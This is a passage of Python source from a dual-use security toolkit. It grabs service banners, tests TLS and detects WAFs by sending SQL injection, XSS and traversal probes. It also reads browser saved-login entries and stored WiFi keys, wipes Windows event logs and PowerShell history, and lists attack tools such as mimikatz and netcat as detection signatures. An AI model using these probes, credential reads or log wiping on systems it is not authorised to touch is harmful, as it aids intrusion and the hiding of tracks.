            auth_match = re.search(r"Authentication\s*:\s*(.+)", detail.stdout)
            key = key_match.group(1).strip() if key_match else "[no key/hidden]"
            auth = auth_match.group(1).strip() if auth_match else "?"
            print(f"  {C.WHITE}{pname:<30}{C.RESET} Auth: {auth:<15} Key: {C.YELLOW}{key}{C.RESET}")

    except Exception as e:
        print(f"{C.RED}[!] Error: {e}{C.RESET}")


def packet_sniffer():
    header("PACKET SNIFFER")
    print(f"{C.YELLOW}[*] Lightweight packet capture using system tools{C.RESET}\n")

    if os.name == "nt":
        print(f"{C.BOLD}[1] Active TCP Connections:{C.RESET}\n")
        try:
            result = _run(["netstat", "-ano"], capture_output=True, text=True, timeout=15)
            conns = []
            for line in result.stdout.splitlines():
                if "ESTABLISHED" in line or "LISTENING" in line or "TIME_WAIT" in line:
                    conns.append(line.strip())

            # Group by state
            states = {}
            for c in conns:
                parts = c.split()
                if len(parts) >= 4:
                    state = parts[3] if len(parts) > 3 else "UNKNOWN"
                    states.setdefault(state, []).append(c)

            for state, lines in sorted(states.items()):
                print(f"  {C.CYAN}[{state}] ({len(lines)}){C.RESET}")
                for l in lines[:15]:
                    parts = l.split()
                    local = parts[1] if len(parts) > 1 else "?"
                    remote = parts[2] if len(parts) > 2 else "?"
                    pid = parts[4] if len(parts) > 4 else parts[-1]
                    print(f"    {C.WHITE}{local:<25} -> {remote:<25} PID:{pid}{C.RESET}")
                if len(lines) > 15:
                    print(f"    {C.DIM}... and {len(lines)-15} more{C.RESET}")

            # DNS cache
            print(f"\n{C.BOLD}[2] DNS Cache (recent lookups):{C.RESET}\n")
            dns = _run(["ipconfig", "/displaydns"], capture_output=True, text=True, timeout=15)
            entries = re.findall(r"Record Name[.\s]*:\s*(.+)", dns.stdout)
            seen = set()
            for entry in entries[:30]:
                entry = entry.strip()
                if entry not in seen:
                    seen.add(entry)
                    print(f"  {C.WHITE}{entry}{C.RESET}")
            if len(entries) > 30:
                print(f"  {C.DIM}... and {len(entries)-30} more entries{C.RESET}")

            # Live monitoring
            print(f"\n{C.BOLD}[3] Live Connection Monitor (5 seconds):{C.RESET}\n")
            baseline = set()
            r1 = _run(["netstat", "-an"], capture_output=True, text=True, timeout=10)
            for line in r1.stdout.splitlines():
                if "ESTABLISHED" in line:
                    baseline.add(line.strip())

            time.sleep(5)

            r2 = _run(["netstat", "-an"], capture_output=True, text=True, timeout=10)
            new_conns = set()
            for line in r2.stdout.splitlines():
                if "ESTABLISHED" in line and line.strip() not in baseline:
                    new_conns.add(line.strip())

            if new_conns:
                print(f"  {C.YELLOW}[*] New connections detected:{C.RESET}")
                for c in new_conns:
                    print(f"  {C.GREEN}[NEW]{C.RESET} {c}")
            else:
                print(f"  {C.GREEN}[+] No new connections in monitoring period{C.RESET}")

        except Exception as e:
            print(f"{C.RED}[!] Error: {e}{C.RESET}")
    else:
        print(f"{C.YELLOW}[*] Use 'tcpdump' or 'wireshark' on Linux{C.RESET}")


def ssl_tls_analyzer():
    header("SSL/TLS ANALYZER")
    target = _clean_domain(input(f"{C.GREEN}[+] Hostname (e.g. example.com): {C.RESET}"))
    if not target:
        return
    port = 443

    print(f"\n{C.CYAN}[*] Analyzing SSL/TLS for {target}:{port}...{C.RESET}\n")

    # Test different protocol versions
    print(f"{C.BOLD}[1] Protocol Support:{C.RESET}")
    tls_versions = [
        ("TLSv1.0", ssl.TLSVersion.TLSv1),
        ("TLSv1.1", ssl.TLSVersion.TLSv1_1),
        ("TLSv1.2", ssl.TLSVersion.TLSv1_2),
        ("TLSv1.3", ssl.TLSVersion.TLSv1_3),
    ]
    supported = []
    for name, ver in tls_versions:
        try:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            ctx.minimum_version = ver
            ctx.maximum_version = ver
            with socket.create_connection((target, port), timeout=8) as sock:
                with ctx.wrap_socket(sock, server_hostname=target) as ssock:
                    supported.append(name)
                    color = C.RED if "1.0" in name or "1.1" in name else C.GREEN
                    print(f"  {color}[+] {name}: SUPPORTED{C.RESET}")
        except (ssl.SSLError, OSError):
            print(f"  {C.DIM}[-] {name}: Not supported{C.RESET}")
        except Exception:
            print(f"  {C.DIM}[-] {name}: Could not test{C.RESET}")

    # Certificate info
    print(f"\n{C.BOLD}[2] Certificate Details:{C.RESET}")
    try:
        ctx = ssl.create_default_context()
        with socket.create_connection((target, port), timeout=10) as sock:
            with ctx.wrap_socket(sock, server_hostname=target) as ssock:
                cert = ssock.getpeercert()
                version = ssock.version()
                cipher = ssock.cipher()

                print(f"  {C.WHITE}Protocol: {version}{C.RESET}")
                print(f"  {C.WHITE}Cipher: {cipher[0]} ({cipher[2]} bit){C.RESET}")

                # Subject
                subject = dict(x[0] for x in cert.get("subject", ()))
                print(f"  {C.WHITE}Subject: {subject.get('commonName', '?')}{C.RESET}")
                print(f"  {C.WHITE}Organization: {subject.get('organizationName', '?')}{C.RESET}")

                # Issuer
                issuer = dict(x[0] for x in cert.get("issuer", ()))
                print(f"  {C.WHITE}Issuer: {issuer.get('commonName', '?')}{C.RESET}")
                print(f"  {C.WHITE}Issuer Org: {issuer.get('organizationName', '?')}{C.RESET}")

                # Dates
                not_before = cert.get("notBefore", "?")
                not_after = cert.get("notAfter", "?")
                print(f"  {C.WHITE}Valid from: {not_before}{C.RESET}")
                print(f"  {C.WHITE}Valid until: {not_after}{C.RESET}")

                # Days remaining
                try:
                    from datetime import datetime as dt2
                    # Try multiple date formats
                    for fmt in ("%b %d %H:%M:%S %Y %Z", "%b %d %H:%M:%S %Y", "%Y-%m-%dT%H:%M:%S"):
                        try:
                            expiry = dt2.strptime(not_after.replace(" GMT", "").strip(), fmt)
                            break
                        except ValueError:
                            continue
                    else:
                        raise ValueError(f"Unknown date format: {not_after}")
                    days_left = (expiry - datetime.now()).days
                    color = C.RED if days_left < 30 else (C.YELLOW if days_left < 90 else C.GREEN)
                    print(f"  {color}Days remaining: {days_left}{C.RESET}")
                except Exception:
                    pass

                # SANs
                sans = cert.get("subjectAltName", ())
                if sans:
                    print(f"\n{C.BOLD}  Subject Alternative Names:{C.RESET}")
                    for san_type, san_val in sans[:20]:
                        print(f"    {C.WHITE}{san_type}: {san_val}{C.RESET}")
                    if len(sans) > 20:
                        print(f"    {C.DIM}... and {len(sans)-20} more{C.RESET}")

                # Serial
                serial = cert.get("serialNumber", "?")
                print(f"  {C.WHITE}Serial: {serial}{C.RESET}")

    except ssl.SSLCertVerificationError as e:
        print(f"  {C.RED}[!] Certificate INVALID: {e}{C.RESET}")
    except Exception as e:
        print(f"  {C.RED}[!] Error: {e}{C.RESET}")

    # Security assessment
    print(f"\n{C.BOLD}[3] Security Assessment:{C.RESET}")
    if any("1.0" in s or "1.1" in s for s in supported):
        print(f"  {C.RED}[FAIL] Outdated TLS versions supported (vulnerable to POODLE/BEAST){C.RESET}")
    if "TLSv1.3" in supported:
        print(f"  {C.GREEN}[PASS] TLS 1.3 supported (most secure){C.RESET}")
    if "TLSv1.2" in supported:
        print(f"  {C.GREEN}[PASS] TLS 1.2 supported{C.RESET}")
    if not supported:
        print(f"  {C.RED}[FAIL] No TLS connection possible{C.RESET}")


def waf_detector():
    header("WAF / FIREWALL DETECTOR")
    target = input(f"{C.GREEN}[+] URL (e.g. https://example.com): {C.RESET}").strip()
    if not target:
        return
    if not target.startswith("http"):
        target = "https://" + target

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    print(f"\n{C.CYAN}[*] Detecting WAF/CDN for {target}...{C.RESET}\n")

    waf_signatures = {
        "Cloudflare": {"headers": ["cf-ray", "cf-cache-status", "__cfduid", "cf-request-id"],
                       "body": ["cloudflare", "cf-browser-verification", "attention required"]},
        "AWS WAF / CloudFront": {"headers": ["x-amz-cf-id", "x-amz-cf-pop", "x-amzn-waf"],
                                  "body": ["aws", "cloudfront"]},
        "Akamai": {"headers": ["x-akamai-transformed", "akamai-origin-hop"],
                    "body": ["akamai", "reference #"]},
        "Sucuri": {"headers": ["x-sucuri-id", "x-sucuri-cache"],
                    "body": ["sucuri", "access denied - sucuri"]},
        "Imperva / Incapsula": {"headers": ["x-iinfo", "x-cdn"],
                                 "body": ["incapsula", "imperva", "visitorid"]},
        "F5 BIG-IP": {"headers": ["x-wa-info", "bigipserver"],
                       "body": ["f5", "the requested url was rejected"]},
        "ModSecurity": {"headers": [],
                         "body": ["mod_security", "modsecurity", "not acceptable"]},
        "DDoS-Guard": {"headers": ["ddos-guard"],
                        "body": ["ddos-guard"]},
        "Barracuda": {"headers": ["barra_counter_session"],
                       "body": ["barracuda"]},
        "Wordfence": {"headers": [],
                       "body": ["wordfence", "generated by wordfence"]},
        "Varnish": {"headers": ["x-varnish", "via"],
                     "body": []},
        "Nginx": {"headers": ["server"],
                   "body": []},
    }

    detected_wafs = []
    try:
        # Normal request
        req = urllib.request.Request(target, headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        })
        resp = urllib.request.urlopen(req, timeout=15, context=ctx)
        headers = {k.lower(): v for k, v in resp.headers.items()}
        body = resp.read(100000).decode(errors="ignore").lower()

        print(f"{C.BOLD}[1] Header Analysis:{C.RESET}")
        for waf_name, sigs in waf_signatures.items():
            for h in sigs["headers"]:
                if h.lower() in headers:
                    detected_wafs.append(waf_name)
                    print(f"  {C.GREEN}[+] {waf_name}{C.RESET} - header: {h} = {headers[h.lower()][:50]}")

        print(f"\n{C.BOLD}[2] Body/Content Analysis:{C.RESET}")
        for waf_name, sigs in waf_signatures.items():
            for sig in sigs["body"]:
                if sig.lower() in body and waf_name not in detected_wafs:
                    detected_wafs.append(waf_name)
                    print(f"  {C.GREEN}[+] {waf_name}{C.RESET} - body contains: '{sig}'")

        # Malicious request to trigger WAF
        print(f"\n{C.BOLD}[3] WAF Trigger Test:{C.RESET}")
        test_payloads = [
            (f"{target}/?id=1' OR '1'='1", "SQL Injection"),
            (f"{target}/?q=<script>alert(1)</script>", "XSS"),
            (f"{target}/etc/passwd", "Path Traversal"),
            (f"{target}/../../../etc/shadow", "Directory Traversal"),
        ]
        for payload_url, attack_type in test_payloads:
            try:
                req2 = urllib.request.Request(payload_url, headers={
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
                })
                resp2 = urllib.request.urlopen(req2, timeout=10, context=ctx)
                print(f"  {C.YELLOW}[?] {attack_type}: {resp2.getcode()} (WAF may not block){C.RESET}")
            except urllib.error.HTTPError as e:
                if e.code in [403, 406, 429, 503]:
                    print(f"  {C.GREEN}[+] {attack_type}: BLOCKED (HTTP {e.code}) - WAF active!{C.RESET}")
                    if "Unknown WAF" not in detected_wafs:
                        detected_wafs.append("Unknown WAF")
                else:
                    print(f"  {C.DIM}[-] {attack_type}: HTTP {e.code}{C.RESET}")
            except Exception:
                print(f"  {C.GREEN}[+] {attack_type}: Connection blocked - WAF active{C.RESET}")

        # Summary
        unique_wafs = sorted(set(detected_wafs))
        print(f"\n{C.BOLD}[4] Detection Summary:{C.RESET}")
        if unique_wafs:
            for w in unique_wafs:
                print(f"  {C.RED}[!] {w} detected{C.RESET}")
        else:
            print(f"  {C.YELLOW}[-] No WAF clearly detected (may be transparent/custom){C.RESET}")

    except Exception as e:
        print(f"{C.RED}[!] Error: {e}{C.RESET}")


def service_fingerprint():
    header("SERVICE FINGERPRINTING")
    target = _clean_domain(input(f"{C.GREEN}[+] Target IP/hostname: {C.RESET}"))
    if not target:
        return

    common_ports = {
        21: ("FTP", b"", True),
        22: ("SSH", b"", True),
        23: ("Telnet", b"", True),
        25: ("SMTP", b"", True),
        53: ("DNS", None, False),
        80: ("HTTP", b"HEAD / HTTP/1.1\r\nHost: {host}\r\n\r\n", False),
        110: ("POP3", b"", True),
        143: ("IMAP", b"", True),
        443: ("HTTPS", None, False),
        445: ("SMB", None, False),
        993: ("IMAPS", None, False),
        995: ("POP3S", None, False),
        1433: ("MSSQL", b"", True),
        3306: ("MySQL", b"", True),
        3389: ("RDP", b"", True),
        5432: ("PostgreSQL", b"", True),
        5900: ("VNC", b"", True),
        6379: ("Redis", b"PING\r\n", False),
        8080: ("HTTP-Alt", b"HEAD / HTTP/1.1\r\nHost: {host}\r\n\r\n", False),
        8443: ("HTTPS-Alt", None, False),
        27017: ("MongoDB", None, False),
    }

    print(f"\n{C.CYAN}[*] Fingerprinting services on {target}...{C.RESET}\n")
    print(f"  {'Port':<8} {'Service':<12} {'State':<10} {'Banner/Version'}")
    print(f"  {'-'*8} {'-'*12} {'-'*10} {'-'*40}")

    for port, (service, probe, wait_first) in sorted(common_ports.items()):
        sock = None
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((target, port))
            if result == 0:
                banner = ""
                try:
                    if wait_first:
                        banner = sock.recv(1024).decode(errors="ignore").strip()
                    elif probe:
                        p = probe.replace(b"{host}", target.encode())
                        sock.send(p)
                        banner = sock.recv(1024).decode(errors="ignore").strip()
                except Exception:
                    pass

                # SSL wrapped services
                if port in [443, 993, 995, 8443] and not banner:
                    sock2 = None
                    try:
                        ctx = ssl.create_default_context()
                        ctx.check_hostname = False
                        ctx.verify_mode = ssl.CERT_NONE
                        sock2 = socket.create_connection((target, port), timeout=5)
                        ssock = ctx.wrap_socket(sock2, server_hostname=target)
                        banner = f"SSL: {ssock.version()} cipher={ssock.cipher()[0]}"
                        ssock.close()
                    except Exception as e:
                        banner = f"SSL error: {str(e)[:30]}"
                        if sock2:
                            sock2.close()

                banner_short = banner.replace("\r", "").replace("\n", " ")[:60]
                print(f"  {C.GREEN}{port:<8}{C.RESET} {service:<12} {'OPEN':<10} {C.WHITE}{banner_short}{C.RESET}")
        except Exception:
            pass
        finally:
            if sock:
                try:
                    sock.close()
                except Exception:
                    pass

    print(f"\n{C.DIM}  Scan complete.{C.RESET}")


# ═══════════════════════════════════════════════════════════════════
#  NEW OPSEC TOOLS
# ═══════════════════════════════════════════════════════════════════

def secure_delete():
    header("SECURE FILE DELETE")
    path = input(f"{C.GREEN}[+] File or folder path to securely delete: {C.RESET}").strip().strip('"')
    if not path or not os.path.exists(path):
        print(f"{C.RED}[!] Path does not exist{C.RESET}")
        return

    passes = 3
    print(f"\n{C.YELLOW}[!] WARNING: This will PERMANENTLY destroy:{C.RESET}")
    print(f"  {C.WHITE}{path}{C.RESET}")
    print(f"  {C.WHITE}Using {passes} overwrite passes (DOD 5220.22-M){C.RESET}")
    confirm = input(f"\n{C.RED}[?] Type 'DELETE' to confirm: {C.RESET}").strip()
    if confirm != "DELETE":
        print(f"{C.YELLOW}[*] Aborted{C.RESET}")
        return

    def shred_file(filepath):
        try:
            size = os.path.getsize(filepath)
            if size > 0:
                with open(filepath, "r+b") as f:
                    for p in range(passes):
                        f.seek(0)
                        if p == 0:
                            f.write(b'\x00' * size)
                        elif p == 1:
                            f.write(b'\xff' * size)
                        else:
                            f.write(os.urandom(size))
                        f.flush()
                        os.fsync(f.fileno())
            # Rename before delete to obscure filename
            directory = os.path.dirname(filepath) or "."
            temp_name = os.path.join(directory, "".join(random.choices(string.ascii_lowercase, k=12)))
            try:
                os.rename(filepath, temp_name)
                os.remove(temp_name)
            except OSError:
                os.remove(filepath)  # fallback: delete without rename
            return True
        except Exception as e:
            print(f"  {C.RED}[!] Error on {filepath}: {e}{C.RESET}")
            return False

    count = 0
    if os.path.isfile(path):
        if shred_file(path):
            count = 1
    elif os.path.isdir(path):
        for root, dirs, files in os.walk(path, topdown=False):
            for f in files:
                fp = os.path.join(root, f)
                if shred_file(fp):
                    count += 1
                    print(f"  {C.GREEN}[+]{C.RESET} Shredded: {f}")
            for d in dirs:
                try:
                    os.rmdir(os.path.join(root, d))
                except Exception:
                    pass
        try:
            os.rmdir(path)
        except Exception:
            pass

    print(f"\n{C.GREEN}[+] Securely deleted {count} file(s) ({passes} overwrite passes){C.RESET}")


def clipboard_cleaner():
    header("CLIPBOARD CLEANER")
    print(f"{C.CYAN}[*] Clipboard contents:{C.RESET}\n")

    if os.name == "nt":
        try:
            result = _run(
                ["powershell", "-Command", "Get-Clipboard"],
                capture_output=True, text=True, timeout=10
            )
            content = result.stdout.strip()
            if content:
                preview = content[:200]
                print(f"  {C.WHITE}{preview}{C.RESET}")
                if len(content) > 200:
                    print(f"  {C.DIM}... ({len(content)} total characters){C.RESET}")

                # Detect sensitive content
                sensitive = []
                if re.search(r'\b\d{16}\b', content):
                    sensitive.append("Credit card number")
                if re.search(r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b', content):
                    sensitive.append("Email address")
                if re.search(r'(password|passwd|pwd|secret|token|api.?key)\s*[:=]', content, re.I):
                    sensitive.append("Possible password/secret")
                if re.search(r'\b\d{3}-\d{2}-\d{4}\b', content):
                    sensitive.append("SSN-like number")
                if sensitive:
                    print(f"\n  {C.RED}[!] Sensitive content detected:{C.RESET}")
                    for s in sensitive:
                        print(f"    {C.RED}- {s}{C.RESET}")
            else:
                print(f"  {C.GREEN}[+] Clipboard is empty{C.RESET}")
                return

            print()
            confirm = input(f"{C.YELLOW}[?] Clear clipboard? (y/n): {C.RESET}").strip().lower()
            if confirm in ("y", "yes", "t", "tak"):
                _run(
                    ["powershell", "-Command", "Set-Clipboard -Value $null"],
                    capture_output=True, text=True, timeout=10
                )
                print(f"{C.GREEN}[+] Clipboard cleared{C.RESET}")
        except Exception as e:
            print(f"{C.RED}[!] Error: {e}{C.RESET}")
    else:
        print(f"{C.YELLOW}[*] Use 'xclip -selection clipboard /dev/null' on Linux{C.RESET}")


def browser_forensics():
    header("BROWSER FORENSICS")
    print(f"{C.CYAN}[*] Analyzing browser data...{C.RESET}\n")

    home = os.path.expanduser("~")
    browsers = {
        "Chrome": os.path.join(home, "AppData", "Local", "Google", "Chrome", "User Data", "Default"),
        "Edge": os.path.join(home, "AppData", "Local", "Microsoft", "Edge", "User Data", "Default"),
        "Firefox": os.path.join(home, "AppData", "Roaming", "Mozilla", "Firefox", "Profiles"),
        "Brave": os.path.join(home, "AppData", "Local", "BraveSoftware", "Brave-Browser", "User Data", "Default"),
        "Opera": os.path.join(home, "AppData", "Roaming", "Opera Software", "Opera Stable"),
    }

    for bname, bpath in browsers.items():
        if not os.path.isdir(bpath):
            continue
        print(f"\n{C.BOLD}  [{bname}]{C.RESET}")

        # History
        hist_file = os.path.join(bpath, "History")
        if bname == "Firefox":
            profiles = [d for d in os.listdir(bpath) if os.path.isdir(os.path.join(bpath, d))]
            if profiles:
                hist_file = os.path.join(bpath, profiles[0], "places.sqlite")

        if os.path.isfile(hist_file):
            tmp = os.path.join(os.environ.get("TEMP", "/tmp"), f"{bname}_hist_copy.db")
            conn = None
            try:
                shutil.copy2(hist_file, tmp)
                conn = sqlite3.connect(tmp)
                if bname == "Firefox":
                    rows = conn.execute("SELECT url, title, last_visit_date FROM moz_places ORDER BY last_visit_date DESC LIMIT 10").fetchall()
                else:
                    rows = conn.execute("SELECT url, title, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 10").fetchall()
                print(f"    {C.WHITE}Recent history ({len(rows)}):{C.RESET}")
                for url, title, _ in rows:
                    title = (title or "")[:40]
                    url_short = (url or "")[:60]
                    print(f"      {C.DIM}{title:<42}{C.RESET} {url_short}")
            except Exception as e:
                print(f"    {C.DIM}History: could not read ({e}){C.RESET}")
            finally:
                if conn:
                    try: conn.close()
                    except Exception: pass
                try: os.remove(tmp)
                except Exception: pass

        # Cookies count
        cookie_file = os.path.join(bpath, "Cookies")
        if os.path.isfile(cookie_file):
            tmp = os.path.join(os.environ.get("TEMP", "/tmp"), f"{bname}_cook_copy.db")
            conn = None
            try:
                shutil.copy2(cookie_file, tmp)
                conn = sqlite3.connect(tmp)
                count = conn.execute("SELECT COUNT(*) FROM cookies").fetchone()[0]
                domains = conn.execute("SELECT DISTINCT host_key FROM cookies").fetchall()
                print(f"    {C.YELLOW}Cookies: {count} total across {len(domains)} domains{C.RESET}")
            except Exception:
                pass
            finally:
                if conn:
                    try: conn.close()
                    except Exception: pass
                try: os.remove(tmp)
                except Exception: pass

        # Login data
        login_file = os.path.join(bpath, "Login Data")
        if os.path.isfile(login_file):
            tmp = os.path.join(os.environ.get("TEMP", "/tmp"), f"{bname}_login_copy.db")
            conn = None
            try:
                shutil.copy2(login_file, tmp)
                conn = sqlite3.connect(tmp)
                logins = conn.execute("SELECT origin_url FROM logins").fetchall()
                print(f"    {C.RED}Saved passwords: {len(logins)} entries{C.RESET}")
                for (url,) in logins[:5]:
                    print(f"      {C.DIM}{url[:70]}{C.RESET}")
            except Exception:
                pass
            finally:
                if conn:
                    try: conn.close()
                    except Exception: pass
                try: os.remove(tmp)
                except Exception: pass

        # Extensions
        ext_dir = os.path.join(bpath, "Extensions")
        if os.path.isdir(ext_dir):
            exts = [d for d in os.listdir(ext_dir) if os.path.isdir(os.path.join(ext_dir, d))]
            print(f"    {C.WHITE}Extensions: {len(exts)} installed{C.RESET}")

        # Size
        total_size = 0
        ff_profiles = [d for d in os.listdir(bpath) if os.path.isdir(os.path.join(bpath, d))] if bname == "Firefox" else []
        base = bpath if bname != "Firefox" or not ff_profiles else os.path.join(bpath, ff_profiles[0])
        for dirpath, dirnames, filenames in os.walk(base):
            for f in filenames:
                try:
                    total_size += os.path.getsize(os.path.join(dirpath, f))
                except Exception:
                    pass
            break  # Only top level for speed
        print(f"    {C.WHITE}Profile size: ~{total_size // (1024*1024)} MB{C.RESET}")


def usb_history():
    header("USB DEVICE HISTORY")
    print(f"{C.CYAN}[*] Scanning USB device history from registry...{C.RESET}\n")

    if os.name != "nt":
        print(f"{C.RED}[!] Windows only{C.RESET}")
        return

    try:
        # USB storage devices
        print(f"{C.BOLD}[1] USB Storage Devices:{C.RESET}\n")
        result = _run(
            ["reg", "query", r"HKLM\SYSTEM\CurrentControlSet\Enum\USBSTOR", "/s"],
            capture_output=True, text=True, timeout=15
        )
        devices = {}
        current_key = ""
        for line in result.stdout.splitlines():
            line = line.strip()
            if line.startswith("HKEY_"):
                current_key = line
            elif "FriendlyName" in line:
                name = line.split("REG_SZ", 1)[-1].strip() if "REG_SZ" in line else line
                devices[current_key] = {"name": name}
            elif "Mfg" in line and "REG_SZ" in line:
                mfg = line.split("REG_SZ", 1)[-1].strip()
                if current_key in devices:
                    devices[current_key]["mfg"] = mfg

        if devices:
            for key, info in devices.items():
                name = info.get("name", "Unknown")
                mfg = info.get("mfg", "")
                print(f"  {C.GREEN}[+]{C.RESET} {name}")
                if mfg:
                    print(f"      {C.DIM}Manufacturer: {mfg}{C.RESET}")
        else:
            print(f"  {C.DIM}No USB storage devices found in registry{C.RESET}")

        # MountedDevices
        print(f"\n{C.BOLD}[2] Mounted Drive Letters (historical):{C.RESET}\n")
        mount = _run(
            ["reg", "query", r"HKLM\SYSTEM\MountedDevices"],
            capture_output=True, text=True, timeout=15
        )
        for line in mount.stdout.splitlines():
            if "\\DosDevices\\" in line:
                parts = line.strip().split()
                if parts:
                    print(f"  {C.WHITE}{parts[0]}{C.RESET}")

        # Portable devices
        print(f"\n{C.BOLD}[3] Portable Devices:{C.RESET}\n")
        portable = _run(
            ["reg", "query", r"HKLM\SOFTWARE\Microsoft\Windows Portable Devices\Devices", "/s"],
            capture_output=True, text=True, timeout=15
        )
        for line in portable.stdout.splitlines():
            if "FriendlyName" in line and "REG_SZ" in line:
                name = line.split("REG_SZ", 1)[-1].strip()
                print(f"  {C.GREEN}[+]{C.RESET} {name}")

        # Recently connected USB count
        print(f"\n{C.BOLD}[4] USB Connection Log (Event Log):{C.RESET}\n")
        evlog = _run(
            ["powershell", "-Command",
             "Get-WinEvent -FilterHashtable @{LogName='System';ProviderName='Microsoft-Windows-USB-USBHUB3-Compliance'} -MaxEvents 10 -ErrorAction SilentlyContinue | Format-Table TimeCreated, Message -AutoSize"],
            capture_output=True, text=True, timeout=15
        )
        if evlog.stdout.strip():
            print(f"  {C.WHITE}{evlog.stdout.strip()[:500]}{C.RESET}")
        else:
            print(f"  {C.DIM}No recent USB events found (or access denied){C.RESET}")

    except Exception as e:
        print(f"{C.RED}[!] Error: {e}{C.RESET}")


def log_cleaner():
    header("WINDOWS LOG VIEWER / CLEANER")
    print(f"{C.CYAN}[*] Windows Event Logs Analysis{C.RESET}\n")

    if os.name != "nt":
        print(f"{C.RED}[!] Windows only{C.RESET}")
        return

    # Show log sizes
    print(f"{C.BOLD}[1] Log Sizes:{C.RESET}\n")
    logs = ["System", "Application", "Security", "Setup",
            "Microsoft-Windows-PowerShell/Operational",
            "Microsoft-Windows-Windows Defender/Operational"]
    for log in logs:
        try:
            result = _run(
                ["powershell", "-Command", f"(Get-WinEvent -ListLog '{log}' -ErrorAction SilentlyContinue) | Select-Object LogName, FileSize, RecordCount, IsEnabled | Format-List"],
                capture_output=True, text=True, timeout=10
            )
            for line in result.stdout.splitlines():
                line = line.strip()
                if line and ":" in line:
                    print(f"  {C.WHITE}{line}{C.RESET}")
            print()
        except Exception:
            pass

    # Recent security events
    print(f"{C.BOLD}[2] Recent Security Events (last 10):{C.RESET}\n")
    try:
        sec = _run(
            ["powershell", "-Command",
             "Get-WinEvent -FilterHashtable @{LogName='Security'} -MaxEvents 10 -ErrorAction SilentlyContinue | Format-Table TimeCreated, Id, Message -AutoSize -Wrap"],
            capture_output=True, text=True, timeout=15
        )
        if sec.stdout.strip():
            for line in sec.stdout.strip().splitlines()[:20]:
                print(f"  {C.WHITE}{line}{C.RESET}")
    except Exception:
        print(f"  {C.DIM}Could not read security log (needs admin){C.RESET}")

    # PowerShell history
    print(f"\n{C.BOLD}[3] PowerShell Command History:{C.RESET}\n")
    ps_hist = os.path.join(os.path.expanduser("~"), "AppData", "Roaming", "Microsoft", "Windows", "PowerShell", "PSReadLine", "ConsoleHost_history.txt")
    if os.path.isfile(ps_hist):
        size = os.path.getsize(ps_hist)
        print(f"  {C.YELLOW}History file: {ps_hist} ({size} bytes){C.RESET}")
        try:
            with open(ps_hist, "r", errors="ignore") as f:
                lines = f.readlines()
            print(f"  {C.WHITE}Total commands: {len(lines)}{C.RESET}")
            print(f"  {C.WHITE}Last 10 commands:{C.RESET}")
            for l in lines[-10:]:
                print(f"    {C.DIM}{l.strip()}{C.RESET}")
        except Exception:
            pass
    else:
        print(f"  {C.DIM}No PowerShell history file found{C.RESET}")

    # Option to clear
    print(f"\n{C.BOLD}[4] Cleanup Options:{C.RESET}")
    print(f"  {C.YELLOW}[a]{C.RESET} Clear Windows Event Logs (requires Admin)")
    print(f"  {C.YELLOW}[b]{C.RESET} Clear PowerShell history")
    print(f"  {C.YELLOW}[c]{C.RESET} Clear temp files")
    print(f"  {C.YELLOW}[0]{C.RESET} Skip / Back")

    choice = input(f"\n{C.GREEN}[?] Choice: {C.RESET}").strip().lower()

    if choice == "a":
        confirm = input(f"{C.RED}[!] This clears ALL event logs. Type 'CLEAR': {C.RESET}").strip()
        if confirm == "CLEAR":
            for log in ["System", "Application", "Security", "Setup", "Windows PowerShell"]:
                _run(
                    ["powershell", "-Command", f"Clear-EventLog -LogName '{log}' -ErrorAction SilentlyContinue"],
                    capture_output=True, text=True, timeout=10
                )
            # Also wevtutil for more logs
            _run(
                ["powershell", "-Command", "Get-WinEvent -ListLog * -ErrorAction SilentlyContinue | ForEach-Object { wevtutil cl $_.LogName 2>$null }"],
                capture_output=True, text=True, timeout=30
            )
            print(f"{C.GREEN}[+] Event logs cleared{C.RESET}")
    elif choice == "b":
        if os.path.isfile(ps_hist):
            try:
                os.remove(ps_hist)
                print(f"{C.GREEN}[+] PowerShell history deleted{C.RESET}")
            except PermissionError:
                print(f"{C.RED}[!] File locked (close PowerShell sessions first){C.RESET}")
            except Exception as e:
                print(f"{C.RED}[!] Error: {e}{C.RESET}")
    elif choice == "c":
        temp_dirs = [os.environ.get("TEMP", ""), os.path.join(os.environ.get("SYSTEMROOT", r"C:\Windows"), "Temp")]
        cleared = 0
        for td in temp_dirs:
            if os.path.isdir(td):
                for f in os.listdir(td):
                    fp = os.path.join(td, f)
                    try:
                        if os.path.isfile(fp):
                            os.remove(fp)
                            cleared += 1
                    except Exception:
                        pass
        print(f"{C.GREEN}[+] Removed {cleared} temp files{C.RESET}")


def process_monitor():
    header("PROCESS MONITOR")
    print(f"{C.CYAN}[*] Analyzing running processes...{C.RESET}\n")

    if os.name != "nt":
        print(f"{C.RED}[!] Windows only currently{C.RESET}")
        return

    try:
        # Get process list with details
        result = _run(
            ["powershell", "-Command",
             "Get-Process | Select-Object Id, ProcessName, Path, CPU, WorkingSet64, StartTime -ErrorAction SilentlyContinue | Sort-Object CPU -Descending | ConvertTo-Json"],
            capture_output=True, text=True, timeout=30
        )
        processes = json.loads(result.stdout) if result.stdout.strip() else []
        if isinstance(processes, dict):
            processes = [processes]

        # Known suspicious process names
        suspicious_names = {
            "meterpreter", "mimikatz", "powersploit", "cobalt", "beacon",
            "nc", "ncat", "netcat", "socat", "chisel", "ligolo",
            "keylogger", "rat", "backdoor", "reverse", "shell",
            "lazagne", "rubeus", "seatbelt", "sharpup", "winpeas",
            "certutil", "bitsadmin",
        }

        suspicious_paths = [
            r"\temp\\", r"\tmp\\", r"\\appdata\\local\\temp",
            r"\\downloads\\", r"\\public\\", r"\\programdata\\",
        ]

        print(f"{C.BOLD}[1] Top CPU Consumers:{C.RESET}\n")
        print(f"  {'PID':<8} {'Name':<25} {'CPU':<10} {'Memory':<12} Path")
        print(f"  {'-'*8} {'-'*25} {'-'*10} {'-'*12} {'-'*30}")

        for proc in processes[:20]:
            pid = proc.get("Id", 0)
            name = proc.get("ProcessName", "?")
